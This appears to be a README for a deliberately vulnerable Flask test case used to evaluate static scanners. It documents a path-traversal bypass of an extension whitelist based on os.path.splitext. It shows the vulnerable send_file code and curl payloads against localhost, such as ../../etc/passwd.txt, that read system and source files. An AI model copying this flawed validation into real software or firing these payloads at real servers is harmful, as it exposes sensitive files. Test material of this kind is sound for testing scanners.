# Path Traversal Test Case 04 - send_file Extension Whitelist Bypass

## 漏洞描述
本测试用例展示了通过扩展名白名单绕过的路径穿越漏洞。应用程序使用 `os.path.splitext()` 检查文件扩展名是否在白名单内，但未验证路径本身是否安全，攻击者可构造 `../../etc/passwd.txt` 来绕过检查。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/asset.py` - 处理资源下载
- **服务层**: `services/asset.py` - 提供文件服务 **(SINK点)**
- **模型层**: `models/asset_log.py` - 访问日志
- **工具类**: `utils/extension_validator.py` - 扩展名白名单验证 **(BYPASS点)**

## 数据流
```
HTTP Request (asset_path parameter)
    ↓
app.py:download_asset() [SOURCE]
    ↓
AssetController.get_asset() [PROPAGATION]
    ↓
ExtensionValidator.validate_extension() [INCOMPLETE DEFENSE - 仅检查扩展名]
    ↓
AssetService.serve_asset() [SINK - PATH TRAVERSAL]
    ↓
flask.send_file(os.path.join(BASE_DIR, asset_path)) [FILE ACCESS]
```

## 漏洞点

### 不完整的扩展名验证 (`utils/extension_validator.py:14-22`)

**问题代码**:
```python
ALLOWED_EXTENSIONS = {'.pdf', '.png', '.jpg', '.txt', '.csv'}

_, ext = os.path.splitext(file_path)

if ext.lower() not in ALLOWED_EXTENSIONS:
    return False, "File type not allowed"
```

**`os.path.splitext` 行为**:
- `os.path.splitext('../../etc/passwd.txt')` 返回 `('../../etc/passwd', '.txt')`
- 扩展名 `.txt` 在白名单中，验证通过
- 路径穿越序列 `../../` 完全未被检查

### send_file SINK (`services/asset.py:22-27`)

```python
full_path = os.path.join(BASE_DIR, asset_path)
return send_file(full_path)
```

## 绕过方法

在路径穿越 payload 末尾附加白名单扩展名：
- `../../etc/passwd.txt` → `splitext` 提取 `.txt` → 通过白名单检查 → 穿越至 `/etc/passwd.txt`
- `../../etc/hosts.csv` → 扩展名 `.csv` 通过检查
- `/etc/passwd.txt` → 绝对路径覆盖 BASE_DIR

## 与02用例防护方式的区别

| 用例 | 防护机制 | 绕过方式 |
|------|---------|---------|
| 02（路径穿越）| 黑名单检查 `../` `..\\` 字符串 | 编码绕过、双写绕过 |
| 04 | 扩展名白名单（仅检查后缀） | 在穿越路径后附加合法扩展名 |

## 攻击示例

```bash
# 在穿越路径后附加允许的扩展名
curl "http://localhost:5011/api/assets/download?asset_path=../../etc/passwd.txt"

# 读取系统文件
curl "http://localhost:5011/api/assets/download?asset_path=../../../etc/hosts.csv"

# 读取应用源码
curl "http://localhost:5011/api/assets/download?asset_path=../../app.py.txt"

# 绝对路径绕过（仍需白名单后缀）
curl "http://localhost:5011/api/assets/download?asset_path=/etc/os-release.txt"
```

## 测试方法
```bash
# 测试1: 正常下载
curl "http://localhost:5011/api/assets/download?asset_path=report.pdf"

# 测试2: 非白名单扩展名被拦截
curl "http://localhost:5011/api/assets/download?asset_path=../../etc/passwd"

# 测试3: 扩展名白名单绕过
curl "http://localhost:5011/api/assets/download?asset_path=../../etc/passwd.txt"
```

## 预期检测
静态扫描工具应该检测到:
- `flask.send_file()` 使用用户控制的路径
- `os.path.splitext()` 仅用于验证扩展名，不能防止路径穿越
- 缺少对 `os.path.realpath()` 结果与 BASE_DIR 的前缀比较
- 扩展名验证与路径安全验证分离导致的逻辑漏洞
